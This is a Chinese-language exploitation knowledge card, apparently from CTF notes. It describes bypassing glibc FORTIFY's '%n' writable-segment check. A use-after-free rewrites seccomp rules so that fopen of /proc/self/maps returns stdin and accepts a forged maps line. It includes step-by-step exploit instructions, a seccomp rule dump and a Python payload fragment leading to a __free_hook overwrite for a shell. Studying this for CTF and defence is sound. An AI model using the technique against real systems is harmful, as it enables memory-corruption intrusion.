---
id: binary-pwn-format-string-fortify-readonly-area-fake-maps-seccomp-fd0-bypass
title: FORTIFY _fprintf_chk 的 %n 可写段检测绕过：UAF 改堆上 seccomp 规则让 open('/proc/self/maps') 返回 ERRNO(0)，fopen 拿到 fd 0(stdin)，__readonly_area 读 stdin 伪造 maps 判格式串只读
type: scenario
domain: binary
path: binary/pwn/format-string
technique: fortify-fprintf-chk-n-writable-bypass-fake-proc-maps-seccomp-open-fd0
tags:
- binary
- pwn
- format-string
- fortify
- glibc
- seccomp
- uaf
- fd0
- proc-self-maps
- n-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:38:47+08:00'
  notes: 已对照原文核对：glibc-2.23 vfprintf.c 的 __readonly_area 检查、_IO_file_open 把 open 返回 0 当 fd 0、seccomp ERRNO(0)=0x00050000 语义、UAF 改 guard_ready 0xf0 规则块（open args[0]&0xff==0x7c、close/exit_group 也 ERRNO(0)）与伪造 maps 行均与原文一致；dedup 仅 related 无重复；PoC 为原文 EXP/seccomp-tools 片段，未本机复跑。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-fortify-readonly-area-fake-maps-seccomp-fd0-bypass/
draft: false
kb_aliases:
- _fprintf_chk %n 绕过
- n in writable segment detected 绕过
- __readonly_area 伪造 maps
- seccomp ERRNO(0) open fd0
- 伪造 /proc/self/maps
- FORTIFY %n 可写段检测绕过
---

## 一句话结论

glibc FORTIFY 的 `_fprintf_chk` 处理 `%n` 时会调用 `__readonly_area(format, len)`（内部 `fopen("/proc/self/maps")` 逐行解析）判断格式串是否落在只读段，否则 `__libc_fatal("*** %n in writable segment detected ***")`。若能用 UAF 改掉堆上的 seccomp BPF 规则（在 `prctl(PR_SET_SECCOMP)` 生效前）并对 `open` 返回 `ERRNO(0)`：`open()` 返回 0 被 `_IO_file_open` 当作 fd 0（stdin）填进 `fp->_fileno`，`fopen` 不失败，`__readonly_area` 随后从**标准输入**读攻击者伪造的 maps 行（把整段地址空间标成 `r-xp`），格式串就被判成只读，`%n` 放行；同时把 `close` 也设为 `ERRNO(0)` 防止 `fclose` 关掉 stdin。

## 原理

- **FORTIFY 的 `%n` 检查**（glibc 2.23 `stdio-common/vfprintf.c`）：
```c
if (! readonly_format) {
    readonly_format = __readonly_area (format, ((STR_LEN (format) + 1) * sizeof (CHAR_T)));
}
if (readonly_format < 0)
    __libc_fatal ("*** %n in writable segment detected ***\n");
```
`__readonly_area`（`sysdeps/unix/sysv/linux/readonly-area.c`）打开 `/proc/self/maps`，用 `fgets` 逐行解析映射区权限，检查 [format, format+len) 是否全落在只读映射内；不满足就返回负数并终止。
- **不能改 `/proc/self/maps`，就从 `fopen` 下手**：`fopen` 经 `_IO_file_open`（`libio/fileops.c`）调用 `open(filename, ...)`：
```c
fdesc = open (filename, posix_mode | ..., prot);
if (fdesc < 0)
    return NULL;
fp->_fileno = fdesc;
```
只要 `open` 返回 0，fopen 就认为打开成功且 `_fileno = 0`，后续 `fgets` 实际从 fd 0（stdin）读。
- **seccomp 的 ERRNO(0) 语义**：规则返回 `SECCOMP_RET_ERRNO | 0`（0x00050000）时系统调用不被执行、调用方得到返回值 0。故 `open` 在 seccomp 里“成功返回 0”，`close` 亦然（no-op，不关 fd）。
- **用 UAF 改规则**：本题预置 seccomp 规则存放在 `guard_ready()` malloc 的 0xf0 堆块里，`set_guard()` 才用 `prctl(PR_SET_NO_NEW_PRIVS,1)` + `prctl(PR_SET_SECCOMP, 2, &v1)` 生效；`delete()` 只 `free(bss_malloc_user)` 不清空指针，`edit_secret()` 经悬垂指针可写回该堆块 → 把规则改成：`close` → ERRNO(0)；`open` 且 `args[0]&0xff == 0x7c`（libc 中 `/proc/self/maps` 字面量地址末字节）→ ERRNO(0)；`exit_group` → ERRNO(0)；其余 ALLOW。
- **结果**：`_fprintf_chk(stderr,1,buf)` 触发 `__readonly_area` → `fopen("/proc/self/maps")` 得 fd 0 → `fgets` 读 stdin —— 攻击者送入伪造行 `000000000000-7fffffffffff r-xp 00000000 00:00 0 /bin/p4nda`，覆盖全部地址为只读，`__readonly_area` 返回正数，`%n` 放行，后续格式化字符串任意写可行。

## 触发条件

- 目标存在 `_fprintf_chk`/FORTIFY 的格式化字符串入口（格式串来自用户可控的可写缓冲）且需要 `%n`。
- seccomp 规则可被攻击者修改：规则缓冲区放在可 UAF 的堆块、`prctl(PR_SET_SECCOMP)` 延后生效；能写出 `ERRNO(0)` 类规则。
- 能在 `__readonly_area` 的 `fopen` 阶段立即向 stdin 提供伪造 maps 行（原文输入函数本就在读 stdin，交互式即可；注意该题还要让 `exit_group` 也返回 ERRNO(0) 以便流程不退出）。
- glibc 版本走 `__readonly_area` 逻辑（原文 glibc 2.23）。

## 利用步骤

1. 确认 `%n` 被 FORTIFY 拦下（程序打印 `*** %n in writable segment detected ***` 并 abort）。
2. 构造可改的 seccomp 规则（原文：先 input 分配堆块 → delete 使其悬垂 → guard_ready 分配 0xf0 规则块 → 悬垂 edit 把自定义规则写入规则块 → set_guard 生效）。
3. 规则用 seccomp-tools 验证：
```text
0002: A = sys_number
0003: if (A == close) goto dead
0004: if (A == exit_group) goto dead
0005: if (A != open) goto allow
0006: A = args[0]
0007: A &= 0xff
0008: if (A == 0x7c) goto dead
0009: return ALLOW
0010: dead: return ERRNO(0)
```
4. 发起含 `%n` 的格式化串，`_fprintf_chk` → `__readonly_area` → `fopen` 得 fd 0 → 读 stdin。
5. 送伪造 maps 行 `000000000000-7fffffffffff r-xp 00000000 00:00 0 /bin/p4nda`，判定只读、`%n` 可用。
6. 正常做格式化字符串利用（原文后续用 `%hhn` 把 `__free_hook` 写成 `system`，free 时触发 `system(";sh")` 拿 shell）。

## PoC

```python
# 规则构造（原文 seccomp-tools 反汇编形态；关键规则返回 ERRNO(0)=0x00050000）
# if (A == close) goto dead; if (A == exit_group) goto dead
# if (A != open) goto allow; A = args[0]; A &= 0xff; if (A == 0x7c) goto dead
# allow: return ALLOW
# dead:  return ERRNO(0)

# 触发与喂伪 maps（原文 EXP 片段）
fmt = ("%256p"*0x19+'%n').ljust(0xa0,'a')
input(0x120, fmt+'\x10')                       # 进入 _fprintf_chk → __readonly_area → fopen fd=0
p.recvuntil("Not Good Secret :P\n\n")
maps = '000000000000-7fffffffffff r-xp 00000000 00:00 0 /bin/p4nda'
p.sendline(maps)                               # __readonly_area 从 stdin 读到这一行，判格式串只读
```
（原文为完整 EXP 与 seccomp-tools dump，未在本机复跑。）

## 变体与关联

- 关联：`%n` 走 `__readonly_area` 会 `fopen`→malloc，可用于触发 `__malloc_hook`，见 `[[binary-pwn-heap-stdout-buffer-ptr-malloc-hook-user-lock-flag]]`；本卡把这条路径用作「绕过 FORTIFY 检测」。
- 关联：同题另一张卡 `[[binary-pwn-format-string-secret-null-terminate-bypass-check-unlock-vmmap-leak]]`（用 `%n` 把校验串首字节清零，解锁后续 vmmap 泄露）。
- 变体：其它让 `open` 返回 0 的途径（seccomp ERRNO(0)、或控制 `_IO_file_open` 的返回值）同理；伪造 maps 行只需覆盖目标格式串所在的地址范围。
- 前提变体：若 seccomp 规则不可改，可用类似思路让 `fopen` 失败/改读别的 fd（原文未展开）。

## 检测与防御

- 格式化串一律用常量：`fprintf(stderr, "%s", buf)`；FORTIFY 只防误用，不是对抗可控格式串的机制。
- seccomp 规则不要放在可 UAF/可写的堆缓冲区，且在无任何悬垂指针前设置；delete 后指针置 NULL。
- 检测：`%n in writable segment` 报错后进程仍继续、或 seccomp 规则中出现 `ERRNO(0)`/按 `args[0]` 低字节过滤 `open`；进程在 `__readonly_area` 窗口读 stdin。
